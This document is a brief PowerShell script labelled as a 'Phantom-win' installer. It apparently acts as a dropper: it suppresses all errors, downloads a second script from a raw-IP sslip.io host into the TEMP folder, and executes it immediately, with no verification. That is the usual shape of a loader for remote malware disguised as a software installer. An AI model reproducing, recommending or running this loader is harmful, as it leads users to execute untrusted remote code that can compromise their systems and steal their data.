# Phantom-win installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Phantom-win loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Phantom-win.ps1' -OutFile $p
& $p
